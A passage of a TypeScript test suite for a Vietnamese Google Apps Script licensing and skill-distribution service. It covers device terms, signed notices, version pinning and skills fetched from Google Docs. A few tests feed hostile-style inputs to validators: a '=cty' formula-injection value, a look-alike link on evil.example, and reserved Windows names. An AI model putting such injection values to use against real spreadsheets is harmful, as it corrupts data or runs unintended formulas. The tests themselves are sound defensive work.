    s.assign.appendRow([machine, 'cty-sai', 'Thêm', '']);
    s.assign.appendRow([machine, 'cty-ngan', 'Thêm', '']);
    s.assign.appendRow([machine, 'cty-dai', 'Thêm', '']);
    s.assign.appendRow([machine, 'Ten Sai', 'Thêm', '']);
    s.assign.appendRow([machine, 'x-admin', 'Thêm', '']);
    s.assign.appendRow([machine, 'cty-a', 'Chạy', '']);
    const p = readPack(s.get({ action: 'status', machine, sk: '-' }).skills, s.publicKey);
    assert.deepEqual(p.skills.map(k => [k.name, k.act]), [['cty-a', 'add']]);
    const note = (i: number) => String(s.assign.rows[i][3]);
    assert.match(note(3), /Không có skill "khong-co"/);
    assert.match(note(4), /name/);
    assert.match(note(5), /description/);
    assert.match(note(6), /45000/);
    assert.match(note(7), /không hợp lệ/);
    assert.match(note(8), /không hợp lệ/);
    assert.match(note(9), /Hành động/);
    assert.match(String(s.lib.rows[5][3]), /^'?Lỗi/); // "=cty": a note, never a formula
    assert.ok(!String(s.lib.rows[5][3]).startsWith('='));
  });

  it('at most 20 skills per machine, the rest noted', () => {
    const s = setup();
    for (let i = 0; i < 22; i++) {
      s.lib.appendRow([`s-${i}`, '1', skillMd(`s-${i}`), '']);
      s.assign.appendRow([machine, `s-${i}`, 'Thêm', '']);
    }
    const p = readPack(s.get({ action: 'status', machine, sk: '-' }).skills, s.publicKey);
    assert.equal(p.skills.length, 20);
    assert.match(String(s.assign.rows[21][3]), /Quá 20/);
  });

  it('works a machine\'s pack out at most once a minute (calls with made-up sk cannot eat the quota)', () => {
    const s = setup();
    s.lib.appendRow(['cty-a', '1', skillMd('cty-a'), '']);
    s.assign.appendRow([machine, 'cty-a', 'Thêm', '']);
    let reads = 0;
    const getRange = s.lib.getRange.bind(s.lib);
    s.lib.getRange = (...a: [number, number, number?, number?]) => { reads++; return getRange(...a); };
    assert.ok(s.get({ action: 'status', machine, sk: '-' }).skills);
    const after = reads;
    for (let i = 0; i < 20; i++) assert.equal(s.get({ action: 'status', machine, sk: 'bia-' + i }).skills, undefined);
    assert.equal(reads, after);
    assert.ok(s.get({ action: 'status', machine }).status, 'status itself still answers');
  });

  it('rejects names Windows cannot use as a folder', () => {
    const s = setup();
    s.lib.appendRow(['con', '1', skillMd('con'), '']);
    s.assign.appendRow([machine, 'con', 'Thêm', '']);
    s.assign.appendRow([machine, 'lpt1', 'Xóa', '']);
    assert.equal(s.get({ action: 'status', machine, sk: '-' }).skills, undefined);
    assert.match(String(s.assign.rows[1][3]), /không hợp lệ/);
    assert.match(String(s.assign.rows[2][3]), /không hợp lệ/);
  });

  it('a machine whose rows were all removed gets one empty pack, then nothing', () => {
    const s = setup();
    s.lib.appendRow(['cty-a', '1', skillMd('cty-a'), '']);
    s.assign.appendRow([machine, 'cty-a', 'Thêm', '']);
    const p = readPack(s.get({ action: 'status', machine, sk: '-' }).skills, s.publicKey);
    s.cache.clear();
    s.assign.rows.splice(1);
    const r = s.get({ action: 'status', machine, sk: digestOf(p.skills) });
    assert.deepEqual(readPack(r.skills, s.publicKey).skills, []);
    assert.equal(s.get({ action: 'status', machine, sk: digestOf([]) }).skills, undefined);
  });
});

describe('skills written in Google Docs (Apps Script, v0.9.8)', () => {
  const machine = 'CC-1A2B-3C4D-5E6F';
  const other = 'CC-9999-8888-7777';
  const docId = '1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789';
  const link = `https://docs.google.com/document/d/${docId}/edit?usp=sharing`;
  // what Google's Markdown export gives for a doc typed with the frontmatter at the top
  const exported = (body = 'Nội dung.') =>
    `\\---\n\n**name:** cty\\-a\\-mep\n\ndescription: Chuẩn vẽ MEP của công ty A \\- layer E\\-\\*. Dùng khi vẽ điện nước.\n\n\\---\n\n# Vẽ MEP\n\n${body}\n`;

  function setup() {
    const s = loadService();
    (s.sandbox.caiDat as () => void)();
    for (const m of [machine, other]) s.get({ action: 'request', machine: m, device: 'PC', user: 'u' });
    s.sheet()!.rows.forEach(r => { if (r[0] === machine || r[0] === other) r[5] = 'Active'; });
    const lib = s.sheets.get('Skill')!;
    const assign = s.sheets.get('Gán skill')!;
    return { ...s, lib, assign };
  }

  it('reads a private doc as the owner, puts the frontmatter back, versions it by its edit time', () => {
    const s = setup();
    s.docs.set(docId, { md: exported(), updated: new Date('2026-11-25T03:04:05Z') });
    s.lib.appendRow(['cty-a-mep', '7', link, '']);
    s.assign.appendRow([machine, 'cty-a-mep', 'Thêm', '']);
    const p = readPack(s.get({ action: 'status', machine, sk: '-' }).skills, s.publicKey);
    assert.equal(p.skills.length, 1);
    const k = p.skills[0];
    assert.equal(k.rev, '20261125030405', 'version = edit time, not the Phiên bản cell');
    assert.ok(k.md!.startsWith('---\nname: cty-a-mep\ndescription: Chuẩn vẽ MEP của công ty A - layer E-*. Dùng khi vẽ điện nước.\n---\n'), k.md);
    assert.ok(k.md!.includes('# Vẽ MEP'));
    assert.equal(k.sha256, b64sha(k.md!));
    assert.match(String(s.lib.rows[1][3]), /Google Docs, bản sửa lúc/);

    // edited doc: new version on the next check (after the 10-minute "up to date" memory and the 2-minute edit-time memory)
    s.cache.delete('skd:' + machine); s.cache.delete('skt:' + machine); s.cache.delete('docrev:' + docId);
    s.docs.set(docId, { md: exported('Bản 2.'), updated: new Date('2026-11-25T05:00:00Z') });
    const p2 = readPack(s.get({ action: 'status', machine, sk: digestOf(p.skills) }).skills, s.publicKey);
    assert.equal(p2.skills[0].rev, '20261125050000');
    assert.ok(p2.skills[0].md!.includes('Bản 2.'));
  });

  it('reads each doc once per edit (cache), and never for a machine it is not assigned to', () => {
    const s = setup();
    s.docs.set(docId, { md: exported(), updated: new Date('2026-11-25T03:04:05Z') });
    s.lib.appendRow(['cty-a-mep', '', link, '']);
    s.assign.appendRow([machine, 'cty-a-mep', 'Thêm', '']);
    s.get({ action: 'status', machine: other, sk: '-' });
    assert.equal(s.fetches.length, 0);
    s.get({ action: 'status', machine, sk: '-' });
    s.cache.delete('skd:' + machine); s.cache.delete('skt:' + machine);
    s.get({ action: 'status', machine, sk: 'x' });
    assert.equal(s.fetches.length, 1);
    assert.ok(s.fetches[0].startsWith('https://www.googleapis.com/drive/v3/files/'));
  });

  it('explains a bad doc in Ghi chú and sends nothing for it', () => {
    const s = setup();
    const ids = ['1MissingMissingMissingMissing00', '1SheetNotADocSheetNotADoc000000', '1NoFrontmatterNoFrontmatter0000', '1FailsToExportFailsToExport0000'];
    s.docs.set(ids[1], { md: '', updated: new Date(), mime: 'application/vnd.google-apps.spreadsheet' });
    s.docs.set(ids[2], { md: '# Chỉ có tiêu đề\n', updated: new Date() });
    s.docs.set(ids[3], { md: '', updated: new Date(), code: 403 });
    ids.forEach((id, i) => {
      s.lib.appendRow([`doc-${i}`, '1', `https://docs.google.com/document/d/${id}/edit`, '']);
      s.assign.appendRow([machine, `doc-${i}`, 'Thêm', '']);
    });
    s.lib.appendRow(['cty-b', '1', skillMd('cty-b'), '']); // pasted content still works next to docs
    s.assign.appendRow([machine, 'cty-b', 'Thêm', '']);
    const p = readPack(s.get({ action: 'status', machine, sk: '-' }).skills, s.publicKey);
    assert.deepEqual(p.skills.map(k => k.name), ['cty-b']);
    assert.match(String(s.lib.rows[1][3]), /không mở được Google Docs/);
    assert.match(String(s.lib.rows[2][3]), /không phải một Google Docs/);
    assert.match(String(s.lib.rows[3][3]), /phần đầu/);
    assert.match(String(s.lib.rows[4][3]), /mã 403/);
  });

  it('only a bare docs.google.com/document link counts as a doc', () => {
    const s = setup();
    const id = s.sandbox.docsId as (c: string) => string | null;
    assert.equal(id(link), docId);
    assert.equal(id(`https://docs.google.com/document/u/0/d/${docId}/edit#heading=h.1`), docId);
    assert.equal(id(`xem https://docs.google.com/document/d/${docId}/edit`), null);
    assert.equal(id(`https://evil.example/document/d/${docId}`), null);
    assert.equal(id(`https://docs.google.com/spreadsheets/d/${docId}/edit`), null);
    assert.equal(id(skillMd('cty-a')), null);
  });
});

describe('Apps Script permissions (appsscript.json, security review 25/11)', () => {
  it('declares exactly the narrow scopes the services in Code.gs need', () => {
    const code = fs.readFileSync(findRepoFile('activation/apps-script/Code.gs.template'), 'utf8')
      + fs.readFileSync(findRepoFile('activation/apps-script/BiMat.gs.template'), 'utf8');
    const manifest = JSON.parse(fs.readFileSync(findRepoFile('activation/apps-script/appsscript.json'), 'utf8')) as { oauthScopes: string[]; runtimeVersion: string };
    const needs: Record<string, string | null> = {
      SpreadsheetApp: 'https://www.googleapis.com/auth/spreadsheets.currentonly',
      MailApp: 'https://www.googleapis.com/auth/script.send_mail',
      DriveApp: 'https://www.googleapis.com/auth/drive.readonly',
      UrlFetchApp: 'https://www.googleapis.com/auth/script.external_request',
      // no scope of their own
      Utilities: null, CacheService: null, LockService: null, PropertiesService: null, ContentService: null, Logger: null, MimeType: null,
      ScriptApp: 'https://www.googleapis.com/auth/script.scriptapp', // weekly email trigger (batEmailHangTuan)
    };
    const used = new Set(code.match(/\b[A-Z][A-Za-z]+(?:App|Service)\b/g) ?? []);
    for (const svc of used) assert.ok(svc in needs, `Code.gs uses ${svc}: add its scope to appsscript.json and to this test`);
    const want = [...new Set([...used].map(s => needs[s]).filter((x): x is string => !!x))].sort();
    assert.deepEqual([...manifest.oauthScopes].sort(), want);
    assert.ok(!manifest.oauthScopes.includes('https://www.googleapis.com/auth/drive'), 'never the full Drive scope');
    assert.equal(manifest.runtimeVersion, 'V8');
  });

  it('caches a doc briefly right after an edit (the export may still be the old text)', () => {
    const s = loadService();
    (s.sandbox.caiDat as () => void)();
    const id = '1FreshFreshFreshFreshFreshFresh00';
    s.docs.set(id, { md: '---\nname: a\ndescription: x\n---\n', updated: new Date(Date.now() - 30_000) });
    (s.sandbox.docsContent as (i: string) => unknown)(id);
    assert.equal(s.ttls.get([...s.ttls.keys()].find(k => k.startsWith('doc:' + id))!), 300);
    assert.equal(s.ttls.get('docrev:' + id), 120);
    const old = '1OldOldOldOldOldOldOldOldOld0000';
    s.docs.set(old, { md: '---\nname: a\ndescription: x\n---\n', updated: new Date(Date.now() - 3_600_000) });
    (s.sandbox.docsContent as (i: string) => unknown)(old);
    assert.equal(s.ttls.get([...s.ttls.keys()].find(k => k.startsWith('doc:' + old))!), 21600);
  });
});

describe('device management 2 (Apps Script, docs/ke-hoach-quan-ly-thiet-bi-v2.md)', () => {
  const machine = 'CC-1A2B-3C4D-5E6F';
  const notice = (line: string) => {
    const p = line.split('|');
    assert.equal(p.length, 5);
    assert.equal(p[0], 'CCN1');
    return { machine: p[1], issued: p[2], body: JSON.parse(Buffer.from(p[3], 'base64url').toString('utf8')) };
  };
  const col = (s: ReturnType<typeof loadService>, header: string) => (s.sheet()!.rows[0] as string[]).indexOf(header);
  const active = (s: ReturnType<typeof loadService>, m = machine) => {
    s.get({ action: 'request', machine: m, device: 'PC', user: 'u' });
    s.row(m)![col(s, 'Trạng thái')] = 'Active';
  };

  it('an older 9-column sheet gets the new columns, dates, colours, versions, overview and log', () => {
    const s = loadService();
    const old = new FakeSheet('Thiết bị');
    old.rows = [
      ['Mã máy', 'Thiết bị', 'User Windows', 'Ngày xin', 'Ngày kích hoạt', 'Trạng thái', 'Lần cuối dùng', 'Phiên bản', 'Ghi chú'],
      [machine, 'PC', 'u', '01/11/2026 08:00', '', 'Active', '02/11/2026 09:30', '0.9.7', 'khách A'],
    ];
    s.sheets.set('Thiết bị', old);
    s.feed.text = releasesFeed(['0.9.8', '0.9.7']);
    (s.sandbox.caiDat as () => void)();
    assert.deepEqual(old.rows[0].slice(9), ['Cập nhật lên bản', 'Kiểu thông báo', 'Thông báo', 'Thông báo đã gửi lúc', 'Đã gỡ lúc',
      'Thời hạn', 'Ngày bắt đầu', 'Hết hạn', 'Còn lại (ngày)']);
    assert.equal(old.rows[1][8], 'khách A', 'data kept');
    const seen = old.rows[1][6] as Date;
    assert.equal(typeof seen.getTime, 'function', 'Lần cuối dùng is a real date now');
    assert.equal(seen.getDate(), 2);
    assert.equal(old.cfRules.length, 4); // idle yellow / red + term orange / red
    (s.sandbox.caiDat as () => void)(); // idempotent
    assert.equal(old.cfRules.length, 4);
    assert.equal(old.rows[0].length, 18);
    const vs = s.sheets.get('Phiên bản')!;
    assert.deepEqual(vs.rows.slice(1).map(r => r[0]), ['0.9.8', '0.9.7']);
    const ov = s.sheets.get('Tổng quan')!;
    assert.equal(ov.rows[3][1], '0.9.8', 'newest release in B4');
    assert.match(String(ov.rows[6][1]), /^=COUNTIF\('Thiết bị'!F2:F,"Chờ duyệt"\)$/);
    assert.ok([...ov.formulas.values()].some(f => f.includes("'Thiết bị'!G2:G<TODAY()-7")));
    assert.equal(s.sheets.get('Nhật ký')!.rows[0][2], 'Sự kiện');
  });

  it('version numbers that Google Sheets turned into dates (2000.9.8) are read and repaired as text', () => {
    const s = loadService();
    active(s);
    const row = s.row(machine)!;
    row[col(s, 'Phiên bản')] = new Date(2000, 8, 8);         // "0.9.8" written by an older server
    row[col(s, 'Cập nhật lên bản')] = new Date(2000, 8, 10); // "0.9.10" chosen in a normal cell
    (s.sandbox.caiDat as () => void)();
    assert.equal(row[col(s, 'Phiên bản')], '0.9.8');
    assert.equal(row[col(s, 'Cập nhật lên bản')], '0.9.10');
    assert.equal((s.sandbox.normVersion as (v: unknown) => string)(new Date(2001, 11, 31)), '1.12.31'); // majors 0–9 only
    assert.equal((s.sandbox.normVersion as (v: unknown) => string)(new Date(2026, 10, 30)), '', 'a real date is not a version');
    // a minimum typed before the cell was text: still understood
    s.sheets.get('Tổng quan')!.rows[2][1] = new Date(2000, 8, 8);
    s.cache.delete('vinfo');
    const n = s.get({ action: 'status', machine, ver: '0.9.7', nt: '1' }).notice.split('|');
    assert.deepEqual(JSON.parse(Buffer.from(n[3], 'base64url').toString('utf8')).update, { version: '0.9.10', min: '0.9.8' });
  });

  it('columns are found by their header: moved columns still work, a renamed Trạng thái is an error mailed once', () => {
    const s = loadService();
    active(s);
    const sh = s.sheet()!;
    // the owner moves "Trạng thái" to the end (and "Mã máy" second)
    sh.rows = sh.rows.map(r => { const x = [...r]; const st = x.splice(5, 1)[0]; x.push(st); const m = x.shift(); x.splice(1, 0, m); return x; });
    s.cache.clear();
    const r = s.get({ action: 'status', machine });
    assert.match(r.status, /\|active\|/);
    // the owner renames the header: no guess, an error (plugins keep their last status for up to 7 days)
    sh.rows[0][sh.rows[0].indexOf('Trạng thái')] = 'Tình trạng';
    const before = s.mails.length;
    const bad = s.get({ action: 'status', machine });
    assert.equal(bad.ok, false);
    assert.match(bad.error, /Trạng thái/);
    s.get({ action: 'status', machine });
    assert.equal(s.mails.length, before + 1, 'one alert, not one per request');
    assert.match(s.mails.at(-1)!.subject, /mất cột tiêu đề/);
  });

  it('a device sheet renamed after it existed is an error, never a new empty sheet that would lock everyone', () => {
    const s = loadService();
    active(s);
    s.sheets.set('Thiết bị (cũ)', s.sheets.get('Thiết bị')!);
    s.sheets.delete('Thiết bị');
    const r = s.get({ action: 'status', machine });
    assert.equal(r.ok, false);
    assert.match(r.error, /Không thấy trang "Thiết bị"/);
    assert.equal(s.sheets.get('Thiết bị'), undefined);
    assert.match(s.mails.at(-1)!.subject, /mất trang Thiết bị/);
  });

  it('nt=1 gets a signed notice: mode, the version chosen for the machine, the owner message once', () => {
    const s = loadService();
    (s.sandbox.caiDat as () => void)();
    active(s);
    assert.equal(s.get({ action: 'status', machine, ver: '0.9.7' }).notice, undefined, 'older plugins (no nt) get nothing new');
    let r = s.get({ action: 'status', machine, ver: '0.9.7', nt: '1' });
    assert.ok(verify(r.notice, s.publicKey));
    let n = notice(r.notice);
    assert.equal(n.machine, machine);
    assert.match(n.issued, /^\d{14}$/);
    assert.deepEqual(n.body, { v: 1, mode: '', pin: null, update: null, message: null });
    const row = s.row(machine)!;
    row[col(s, 'Kiểu thông báo')] = 'Báo + nút Tải về';
    row[col(s, 'Cập nhật lên bản')] = 'v0.9.8';
    row[col(s, 'Thông báo')] = 'Chiều nay 17h bảo trì máy chủ.\nLưu bản vẽ trước nhé.';
    r = s.get({ action: 'status', machine, ver: '0.9.7', nt: '1' });
    n = notice(r.notice);
    assert.equal(n.body.mode, 'download');
    assert.deepEqual(n.body.update, { version: '0.9.8' });
    assert.equal(n.body.pin, '0.9.8');
    assert.equal(n.body.message.text, 'Chiều nay 17h bảo trì máy chủ.\nLưu bản vẽ trước nhé.');
    assert.match(n.body.message.id, /^[A-Za-z0-9_-]{43}$/);
    assert.ok(String(row[col(s, 'Thông báo đã gửi lúc')]).length > 0);
    const log = s.sheets.get('Nhật ký')!.rows.map(x => x[2]);
    assert.ok(log.includes('Đã gửi thông báo') && log.includes('Báo phiên bản'));
    // sent again (the plugin shows it once), logged once
    s.get({ action: 'status', machine, ver: '0.9.7', nt: '1' });
    assert.equal(s.sheets.get('Nhật ký')!.rows.filter(x => x[2] === 'Đã gửi thông báo').length, 1);
    // already on the chosen version: no update
    n = notice(s.get({ action: 'status', machine, ver: '0.9.8', nt: '1' }).notice);
    assert.equal(n.body.update, null);
    assert.equal(n.body.pin, '0.9.8', 'still pinned once it runs the chosen version');
    for (const [cell, mode] of [['Không báo', 'none'], ['Chỉ báo', 'notify'], ['  chỉ  BÁO ', 'notify'], ['gì đó', '']]) {
      row[col(s, 'Kiểu thông báo')] = cell;
      assert.equal(notice(s.get({ action: 'status', machine, nt: '1' }).notice).body.mode, mode);
    }
    // a pending / disabled machine gets no notice
    row[col(s, 'Trạng thái')] = 'Disabled';
    assert.equal(s.get({ action: 'status', machine, nt: '1' }).notice, undefined);
  });

  it('below the minimum version of Tổng quan: update to the newest release, marked min; message capped at 500', () => {
    const s = loadService();
    (s.sandbox.caiDat as () => void)();
    active(s);
    s.sheets.get('Tổng quan')!.rows[2][1] = '0.9.8'; // B3: the owner's minimum
    s.cache.delete('vinfo');
    let n = notice(s.get({ action: 'status', machine, ver: '0.9.6', nt: '1' }).notice);
    assert.deepEqual(n.body.update, { version: '0.9.8', min: '0.9.8' });
    n = notice(s.get({ action: 'status', machine, ver: '0.9.10', nt: '1' }).notice);
    assert.equal(n.body.update, null, '0.9.10 is above 0.9.8 (numbers, not text)');
    // chosen version below the minimum: the minimum wins; chosen version high enough: it is kept
    s.row(machine)![col(s, 'Cập nhật lên bản')] = '0.9.7';
    n = notice(s.get({ action: 'status', machine, ver: '0.9.6', nt: '1' }).notice);
    assert.deepEqual(n.body.update, { version: '0.9.8', min: '0.9.8' });
    s.sheets.get('Tổng quan')!.rows[2][1] = '0.9.7';
    s.cache.delete('vinfo');
    s.row(machine)![col(s, 'Cập nhật lên bản')] = '0.9.7';
    n = notice(s.get({ action: 'status', machine, ver: '0.9.6', nt: '1' }).notice);
    assert.deepEqual(n.body.update, { version: '0.9.7', min: '0.9.7' });
    s.row(machine)![col(s, 'Cập nhật lên bản')] = '';
    s.row(machine)![col(s, 'Thông báo')] = 'x'.repeat(800);
    n = notice(s.get({ action: 'status', machine, nt: '1' }).notice);
    assert.equal(n.body.message.text.length, 500);
  });

  it('the version list merges GitHub releases with versions typed by the owner, newest first', () => {
    const s = loadService();
    (s.sandbox.caiDat as () => void)();
    const vs = s.sheets.get('Phiên bản')!;
    vs.rows.push(['0.9.5'], ['bản lạ']);
    s.feed.text = releasesFeed(['0.9.10', '0.9.9']);
    s.feed.latest = '0.9.10';
    (s.sandbox.refreshVersions as (f: boolean) => void)(true);
    assert.deepEqual(vs.rows.slice(1, 7).map(r => r[0]), ['0.9.10', '0.9.9', '0.9.8', '0.9.7', '0.9.6', '0.9.5']);
    assert.equal(s.sheets.get('Tổng quan')!.rows[3][1], '0.9.10');
    // GitHub unreachable: the list stays, nothing breaks; read at most every 6 hours otherwise
    s.feed.code = 503;
    (s.sandbox.refreshVersions as (f: boolean) => void)(true);
    assert.equal(vs.rows[1][0], '0.9.10');
    const reads = s.feed.reads;
    (s.sandbox.refreshVersions as (f: boolean) => void)(false);
    assert.equal(s.feed.reads, reads);
  });

  it('an uninstall is noted in "Đã gỡ lúc" only and cleared when the machine runs again', () => {
    const s = loadService();
    assert.deepEqual(s.get({ action: 'uninstall', machine, ver: '0.9.9' }), { ok: true, noted: false });
    active(s);
    s.get({ action: 'status', machine, ver: '0.9.9' });
    assert.deepEqual(s.get({ action: 'uninstall', machine, ver: '0.9.9' }), { ok: true, noted: true });
    const row = s.row(machine)!;
    assert.match(String(row[col(s, 'Đã gỡ lúc')]), /\(0\.9\.9\)$/);
    assert.equal(row[col(s, 'Trạng thái')], 'Active', 'a note only');
    assert.deepEqual(s.get({ action: 'uninstall', machine }), { ok: true, noted: false }, 'once per 30 minutes');
    s.get({ action: 'status', machine, ver: '0.9.9' }); // reinstalled
    assert.equal(row[col(s, 'Đã gỡ lúc')], '');
    assert.ok(s.sheets.get('Nhật ký')!.rows.some(x => x[2] === 'Đã gỡ cài đặt'));
  });

  it('onEdit logs the owner changing Trạng thái / Cập nhật lên bản / Kiểu thông báo / Thông báo, old → new', () => {
    const s = loadService();
    active(s);
    const sh = s.sheet()!;
    const at = (header: string) => col(s, header) + 1;
    const edit = (c: number, oldValue: unknown, value: unknown, rows = 1, cols = 1, sheet = sh) => (s.sandbox.onEdit as (e: unknown) => void)({
      oldValue, value,
      range: { getSheet: () => sheet, getRow: () => 2, getColumn: () => c, getNumRows: () => rows, getNumColumns: () => cols, getA1Notation: () => 'F2:G3' },
    });
    edit(at('Trạng thái'), 'Active', 'Disabled');
    edit(at('Thông báo'), undefined, 'Xin chào');
    edit(at('Ghi chú'), '', 'không ghi'); // not watched
    edit(at('Trạng thái'), undefined, undefined, 2, 2);
    edit(at('Trạng thái'), 'a', 'b', 1, 1, s.sheets.get('Nhật ký')!); // another sheet
    const log = s.sheets.get('Nhật ký')!.rows.slice(1).filter(x => String(x[2]).startsWith('Sửa'));
    assert.deepEqual(log.map(x => [x[1], x[2], x[3]]), [
      [machine, 'Sửa Trạng thái', 'Active → Disabled'],
      [machine, 'Sửa Thông báo', '(trống) → Xin chào'],
      ['', 'Sửa nhiều ô', 'trang Thiết bị, F2:G3'],
    ]);
  });

  it('the log keeps the newest 5 000 rows', () => {
    const s = loadService();
    (s.sandbox.caiDat as () => void)();
    const lg = s.sheets.get('Nhật ký')!;
    for (let i = 0; i < 5200; i++) lg.rows.push([new Date(), '', 'x', String(i)]);
    (s.sandbox.logEvent as (m: string, e: string, d: string) => void)('', 'mới', 'cuối');
    assert.equal(lg.rows.length, 5001);
    assert.equal(lg.rows.at(-1)![3], 'cuối');
  });

  it('weekly email: one trigger however often it is turned on, and a summary of what needs a look', () => {
    const s = loadService();
    (s.sandbox.batEmailHangTuan as () => void)();
    (s.sandbox.batEmailHangTuan as () => void)();
    assert.deepEqual(s.triggers, ['guiEmailHangTuan']);
    (s.sandbox.tatEmailHangTuan as () => void)();
    assert.deepEqual(s.triggers, []);
    (s.sandbox.caiDat as () => void)();
    active(s);
    active(s, 'CC-0000-0000-0001');
    const old = s.row('CC-0000-0000-0001')!;
    old[col(s, 'Lần cuối dùng')] = new Date(Date.now() - 40 * 86400000);
    old[col(s, 'Phiên bản')] = '0.9.6';
    const before = s.mails.length;
    (s.sandbox.guiEmailHangTuan as () => void)();
    assert.equal(s.mails.length, before + 1);
    const m = s.mails.at(-1)!;
    assert.match(m.subject, /Tóm tắt thiết bị tuần/);
    assert.match(m.body, /Tổng: 2 máy — Chờ duyệt 0, Active 2, Disabled 0/);
    assert.match(m.body, /Lâu không dùng ≥ 30 ngày \(1\):\n {2}- CC-0000-0000-0001/);
    assert.match(m.body, /Chưa ở bản mới nhất \(1\):\n {2}- CC-0000-0000-0001 — PC \(u\), bản 0\.9\.6/);
  });
});

describe('usage term per machine (Apps Script, docs/ke-hoach-thoi-han-thiet-bi.md)', () => {
  const machine = 'CC-1A2B-3C4D-5E6F';
  const DAY = 86400000;
  const col = (s: ReturnType<typeof loadService>, header: string) => (s.sheet()!.rows[0] as string[]).indexOf(header);
  const text = (d: Date) => `${p2(d.getDate())}/${p2(d.getMonth() + 1)}/${d.getFullYear()} ${p2(d.getHours())}:${p2(d.getMinutes())}`;
  const setup = (s = loadService(), m = machine) => {
    (s.sandbox.caiDat as () => void)();
    s.get({ action: 'request', machine: m, device: 'PC', user: 'u' });
    s.row(m)![col(s, 'Trạng thái')] = 'Active';
    return s;
  };
  /** The owner picks a value in the sheet: the cell changes, then the simple trigger runs. */
  const pick = (s: ReturnType<typeof loadService>, header: string, value: unknown, m = machine) => {
    const sh = s.sheet()!;
    const row = sh.rows.indexOf(s.row(m)!) + 1;
    const c = col(s, header) + 1;
    s.row(m)![c - 1] = value;
    (s.sandbox.onEdit as (e: unknown) => void)({
      value, range: { getSheet: () => sh, getRow: () => row, getColumn: () => c, getNumRows: () => 1, getNumColumns: () => 1, getA1Notation: () => 'X' },
    });
  };
  const term = (line: string) => { const p = line.split('|'); assert.equal(p.length, 6); assert.equal(p[0], 'CCT1'); return p; };

  it('choosing "7 ngày" starts now: Ngày bắt đầu / Hết hạn as text, Còn lại as a formula, a signed CCT1 for tm=1', () => {
    const s = setup();
    const before = Date.now();
    pick(s, 'Thời hạn', '7 ngày');
    const row = s.row(machine)!;
    const start = String(row[col(s, 'Ngày bắt đầu')]);
    assert.match(start, /^\d{2}\/\d{2}\/\d{4} \d{2}:\d{2}$/);
    const end = new Date(Math.floor(before / 60000) * 60000 + 7 * DAY);
    assert.equal(row[col(s, 'Hết hạn')], text(new Date((s.sandbox.parseDate as (v: unknown) => Date)(start).getTime() + 7 * DAY)));
    assert.ok(Math.abs((s.sandbox.parseDate as (v: unknown) => Date)(row[col(s, 'Hết hạn')]).getTime() - end.getTime()) <= 60000);
    assert.match(String(row[col(s, 'Còn lại (ngày)')]), /^=IF\(\w+\d+="","",IFERROR\(IF\(DATE\(/);
    assert.ok(s.sheets.get('Nhật ký')!.rows.some(x => x[2] === 'Sửa Thời hạn' && x[3] === '(trống) → 7 ngày'));
    const r = s.get({ action: 'status', machine, ver: '0.9.12', tm: '1' });
    assert.match(r.status, /\|active\|/);
    assert.ok(r.license);
    assert.ok(verify(r.term, s.publicKey));
    const p = term(r.term);
    assert.equal(p[1], machine);
    assert.equal(p[2], '7');
    assert.match(p[3], /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}Z$/);
    assert.ok(Math.abs(Date.parse(p[3]) - end.getTime()) <= 60000);
    assert.match(p[4], /^\d{14}$/);
    assert.equal(s.get({ action: 'status', machine }).term, undefined, 'older plugins (no tm) get nothing new');
  });

  it('past the end: status "expired" (no licence, no notice), logged once; choosing the term again renews from now', () => {
    const s = setup();
    pick(s, 'Thời hạn', '3 ngày');
    pick(s, 'Ngày bắt đầu', text(new Date(Date.now() - 4 * DAY))); // the owner types a start 4 days ago
    const row = s.row(machine)!;
    assert.equal(row[col(s, 'Trạng thái')], 'Active', 'Trạng thái stays as it is');
    let r = s.get({ action: 'status', machine, ver: '0.9.12', tm: '1', nt: '1' });
    assert.match(r.status, /^CCS1\|CC-1A2B-3C4D-5E6F\|expired\|/);
    assert.ok(verify(r.status, s.publicKey));
    assert.equal(r.license, undefined);
    assert.equal(r.notice, undefined);
    assert.ok(Date.parse(term(r.term)[3]) < Date.now());
    s.get({ action: 'status', machine, tm: '1' });
    assert.equal(s.sheets.get('Nhật ký')!.rows.filter(x => x[2] === 'Hết thời hạn sử dụng').length, 1);
    // a right key does not lift it either
    const key = (s.sandbox.makeKey as (m: string) => string)(machine);
    const a = s.get({ action: 'activate', machine, key });
    assert.equal(a.ok, true);
    assert.match(a.status, /\|expired\|/);
    // renew: the same term chosen again counts from now
    pick(s, 'Thời hạn', '3 ngày');
    r = s.get({ action: 'status', machine, tm: '1' });
    assert.match(r.status, /\|active\|/);
    assert.ok(Date.parse(term(r.term)[3]) > Date.now() + 2 * DAY);
  });

  it('a start typed as a date or short form is kept and rewritten as text; Vĩnh viễn / empty clears everything', () => {
    const s = setup();
    pick(s, 'Thời hạn', '30 ngày');
    pick(s, 'Ngày bắt đầu', new Date(2026, 10, 20, 9, 30)); // Sheets made it a real date
    const row = s.row(machine)!;
    assert.equal(row[col(s, 'Ngày bắt đầu')], '20/11/2026 09:30');
    assert.equal(row[col(s, 'Hết hạn')], '20/12/2026 09:30');
    pick(s, 'Ngày bắt đầu', '1/12/2026');
    assert.equal(row[col(s, 'Ngày bắt đầu')], '01/12/2026 00:00');
    assert.equal(row[col(s, 'Hết hạn')], '31/12/2026 00:00');
    for (const v of ['Vĩnh viễn', '']) {
      pick(s, 'Thời hạn', '7 ngày');
      pick(s, 'Thời hạn', v);
      assert.deepEqual([row[col(s, 'Ngày bắt đầu')], row[col(s, 'Hết hạn')], row[col(s, 'Còn lại (ngày)')]], ['', '', '']);
      const p = term(s.get({ action: 'status', machine, tm: '1' }).term);
      assert.deepEqual([p[2], p[3]], ['0', '-']);
    }
  });

  it('a term pasted without the trigger gets its start at the next status; terms are read leniently', () => {
    const s = setup();
    s.row(machine)![col(s, 'Thời hạn')] = '15 ngày'; // pasted: onEdit saw a multi-cell edit elsewhere
    const p = term(s.get({ action: 'status', machine, tm: '1' }).term);
    assert.equal(p[2], '15');
    assert.match(String(s.row(machine)![col(s, 'Ngày bắt đầu')]), /^\d{2}\/\d{2}\/\d{4} /);
    const days = s.sandbox.termDays as (v: unknown) => number;
    assert.deepEqual(['3 ngày', ' 30  Ngày ', '15 ngày', 'Vĩnh viễn', '', 'abc', '0 ngày', '9999 ngày', null].map(days),
      [3, 30, 15, 0, 0, 0, 0, 0, 0]);
  });

  it('a pasted block of terms (several rows) starts each of them; Disabled stays Disabled when expired', () => {
    const s = setup();
    setup(s, 'CC-0000-0000-0001');
    const sh = s.sheet()!;
    const c = col(s, 'Thời hạn') + 1;
    s.row(machine)![c - 1] = '7 ngày';
